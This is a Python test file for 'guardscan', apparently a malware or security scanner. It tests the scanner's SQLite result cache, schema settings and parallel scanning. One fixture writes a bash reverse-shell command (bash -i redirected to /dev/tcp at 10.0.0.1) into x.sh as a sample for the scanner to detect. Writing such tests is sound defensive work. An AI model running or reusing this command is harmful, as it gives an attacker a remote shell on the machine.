"""SQLite file cache: hits, touched-but-unchanged, content change, ruleset change, --no-cache."""

from __future__ import annotations

import os
from pathlib import Path

from guardscan import engine
from guardscan.config import ScanConfig
from guardscan.db import Database
from tests.threats import J


def _run(root: Path, home: Path, db: Database, **kw: object) -> engine.ScanReport:
    return engine.run(ScanConfig(root=root, data_dir=home, **kw), db=db)  # type: ignore[arg-type]


def test_cache_lifecycle(tmp_path: Path, data_dir: Path) -> None:
    root = tmp_path / "src"
    root.mkdir()
    bad = root / "x.sh"
    bad.write_text(J(["bash -i >& /dev/", "tcp/10.0.0.1/1 0>&1\n"]))
    (root / "ok.py").write_text("print(1)\n")
    db = Database(data_dir / "guardscan.db")
    try:
        first = _run(root, data_dir, db)
        assert first.files_cached == 0

        second = _run(root, data_dir, db)
        assert second.files_cached == 2
        assert [f.rule_id for f in second.findings()] == [f.rule_id for f in first.findings()]
        assert second.findings()[0].path == "x.sh"

        st = bad.stat()
        os.utime(bad, ns=(st.st_atime_ns, st.st_mtime_ns + 5_000_000_000))  # touched, same content
        third = _run(root, data_dir, db)
        assert third.files_cached == 2

        bad.write_text("echo fixed\n")
        fourth = _run(root, data_dir, db)
        assert fourth.files_cached == 1 and fourth.findings() == []

        no_cache = _run(root, data_dir, db, use_cache=False)
        assert no_cache.files_cached == 0

        (data_dir / "rules" / "custom" / "extra.yar").write_text(
            'rule extra { meta: id = "X-1" severity = "low" strings: $a = "zzz" condition: $a }'
        )
        after_rules = _run(root, data_dir, db)
        assert after_rules.files_cached == 0, "a ruleset change must invalidate the cache"
    finally:
        db.close()


def test_schema_version_and_wal(data_dir: Path) -> None:
    db = Database(data_dir / "guardscan.db")
    try:
        assert db._query("PRAGMA journal_mode")[0][0] == "wal"
        assert db._query("PRAGMA user_version")[0][0] == 1
    finally:
        db.close()
    Database(data_dir / "guardscan.db").close()  # reopening an existing DB is a no-op migration


def test_process_pool_matches_in_process(threat_dir: Path, data_dir: Path, monkeypatch) -> None:
    in_process = engine.run(ScanConfig(root=threat_dir, data_dir=data_dir, workers=1, use_cache=False))
    monkeypatch.setattr(engine, "PROCESS_THRESHOLD_BYTES", 0)
    cfg = ScanConfig(root=threat_dir, data_dir=data_dir, workers=2, use_cache=False)
    assert engine._process_count(cfg, [], {}, "", explicit_scanner=False) == 2
    pooled = engine.run(cfg)
    key = lambda r: [(f.location, f.rule_id, f.severity) for f in r.findings()]  # noqa: E731
    assert key(pooled) == key(in_process) and pooled.files_scanned == in_process.files_scanned
